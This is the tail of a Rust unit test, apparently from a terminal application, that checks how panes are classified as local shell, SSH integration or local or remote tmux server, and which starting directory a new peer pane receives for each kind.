        assert_eq!(kind(false, false, true), LeaderKind::LocalShell);
        assert_eq!(kind(true, false, false), LeaderKind::SshIntegration);
        // A tmux integration pane reached through SSH Integration is on the host, whatever the
        // server's locality says.
        assert_eq!(kind(true, true, false), LeaderKind::SshIntegration);
        assert_eq!(kind(true, true, true), LeaderKind::SshIntegration);
        assert_eq!(kind(false, true, true), LeaderKind::TmuxLocalServer);
        // Covers both a server known to be remote and one whose locality isn't known yet.
        assert_eq!(kind(false, true, false), LeaderKind::TmuxOtherServer);

        // Starting directory choice by kind.
        assert_eq!(WorkgroupPeerStartingDirectory::for_leader(LeaderKind::LocalShell), WorkgroupPeerStartingDirectory::LeadersCurrentDirectory);
        assert_eq!(WorkgroupPeerStartingDirectory::for_leader(LeaderKind::TmuxLocalServer), WorkgroupPeerStartingDirectory::LeadersCurrentDirectory);
        assert_eq!(WorkgroupPeerStartingDirectory::for_leader(LeaderKind::SshIntegration), WorkgroupPeerStartingDirectory::LeadersDirectoryOnHost);
        // A path on another machine must never be used as a local directory.
        assert_eq!(WorkgroupPeerStartingDirectory::for_leader(LeaderKind::TmuxOtherServer), WorkgroupPeerStartingDirectory::HomeDirectory);
    }
}
